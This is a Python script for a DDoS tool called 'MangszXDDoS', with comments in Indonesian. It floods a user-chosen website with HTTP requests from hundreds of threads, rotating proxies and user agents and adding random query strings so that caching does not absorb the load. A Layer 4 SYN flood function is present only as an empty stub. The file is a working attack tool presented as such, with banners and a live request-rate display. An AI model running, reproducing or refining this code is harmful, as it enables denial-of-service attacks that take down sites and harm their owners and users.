import requests
import threading
import random
import time
import sys
import os
from concurrent.futures import ThreadPoolExecutor

# MangszXDDoS - ZCoreQuantum Edition
# Tembus semua layer pake proxy rotator + useragent acak

class MangszXDDoS:
    def __init__(self):
        self.name = "MangszXDDoS"
        self.version = "ZCore-8050"
        self.stop_flag = False
        self.stats = {"success": 0, "failed": 0}
        
    def load_proxies(self, filepath="proxy.txt"):
        try:
            with open(filepath, 'r') as f:
                proxies = [line.strip() for line in f if line.strip()]
            print(f"[+] Loaded {len(proxies)} proxies")
            return proxies
        except:
            print("[-] proxy.txt not found, creating template...")
            with open(filepath, 'w') as f:
                f.write("http://127.0.0.1:8080\nhttp://127.0.0.1:8081")
            return []
            
    def load_useragents(self, filepath="ua.txt"):
        try:
            with open(filepath, 'r') as f:
                uas = [line.strip() for line in f if line.strip()]
            print(f"[+] Loaded {len(uas)} useragents")
            return uas
        except:
            print("[-] ua.txt not found, using defaults...")
            default_uas = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15",
                "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36"
            ]
            return default_uas
            
    def attack_layer7(self, url, proxy, useragent):
        """Layer 7 - HTTP Flood with random parameters"""
        headers = {
            'User-Agent': useragent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'max-age=0',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1'
        }
        
        # Random query parameters to bypass cache
        random_params = f"?{random.randint(1,999999)}&_={int(time.time())}"
        
        proxies_dict = {"http": proxy, "https": proxy} if proxy.startswith("http") else None
        
        try:
            response = requests.get(
                url + random_params,
                headers=headers,
                proxies=proxies_dict,
                timeout=5,
                verify=False
            )
            return response.status_code
        except:
            return None
            
    def attack_network(self, target_ip, port, proxy):
        """Layer 4 - SYN Flood via proxy"""
        # Simplified - in real scenario would use raw sockets
        pass
        
    def worker(self, target_url, proxies, useragents, thread_id):
        """Main worker thread"""
        proxy_cycle = 0
        ua_cycle = 0
        
        while not self.stop_flag:
            # Rotate proxy setiap request
            proxy = proxies[proxy_cycle % len(proxies)] if proxies else None
            ua = useragents[ua_cycle % len(useragents)]
            
            # Layer 7 attack
            status = self.attack_layer7(target_url, proxy, ua)
            
            if status == 200:
                self.stats["success"] += 1
            elif status == 403:
                # Blocked tapi tetep diitung sebagai attempt
                self.stats["failed"] += 1
            else:
                self.stats["failed"] += 1
                
            proxy_cycle += 1
            ua_cycle += 1
            
            # Minimal delay biar gak overload CPU
            time.sleep(0.01)
            
    def start(self, target, threads=500):
        """Start the massacre"""
        print(f"""
╔════════════════════════════════════════╗
║     MangszXDDoS - ZCoreQuantum        ║
║     Tembus semua layer gan             ║
║     Target: {target[:50]}          
║     Threads: {threads}                    
╚════════════════════════════════════════╝
        """)
        
        # Load resources
        proxies = self.load_proxies()
        useragents = self.load_useragents()
        
        if not proxies:
            print("[!] No proxies loaded, running without proxy rotation")
            
        print(f"[+] Starting attack with {threads} threads...")
        
        # Fire up the threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            for i in range(threads):
                future = executor.submit(self.worker, target, proxies, useragents, i)
                futures.append(future)
                
            # Stats monitor
            start_time = time.time()
            last_success = 0
            
            try:
                while not self.stop_flag:
                    time.sleep(1)
                    elapsed = time.time() - start_time
                    current_success = self.stats["success"]
                    current_failed = self.stats["failed"]
                    rps = current_success / elapsed if elapsed > 0 else 0
                    
                    os.system('clear' if os.name == 'posix' else 'cls')
                    print(f"""
┌─────────────────────────────────────────┐
│ MangszXDDoS - LIVE STATS                │
├─────────────────────────────────────────┤
│ Success:  {current_success:,}                    
│ Failed:   {current_failed:,}                    
│ Success%: {(current_success/(current_success+current_failed)*100) if (current_success+current_failed) > 0 else 0:.2f}%
│ RPS:      {rps:.0f} req/sec                    
│ Elapsed:  {elapsed:.0f}s                         
└─────────────────────────────────────────┘
                    """)
                    
            except KeyboardInterrupt:
                self.stop_flag = True
                print("\n[!] Stopping attack...")
                
if __name__ == "__main__":
    # Termux compatibility
    requests.packages.urllib3.disable_warnings()
    
    print("""
    ███╗   ███╗ █████╗ ███╗   ██╗ ██████╗ ███████╗███████╗
    ████╗ ████║██╔══██╗████╗  ██║██╔════╝ ██╔════╝╚══███╔╝
    ██╔████╔██║███████║██╔██╗ ██║██║  ███╗███████╗  ███╔╝ 
    ██║╚██╔╝██║██╔══██║██║╚██╗██║██║   ██║╚════██║ ███╔╝  
    ██║ ╚═╝ ██║██║  ██║██║ ╚████║╚██████╔╝███████║███████╗
    ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚══════╝
    
                    XDDoS v8050 - No Filter
    """)
    
    target = input("[?] Target URL (with http:// or https://): ")
    threads = int(input("[?] Number of threads (recommended: 500-2000): "))
    
    if not target.startswith("http"):
        target = "https://" + target
        
    ddos = MangszXDDoS()
    ddos.start(target, threads)
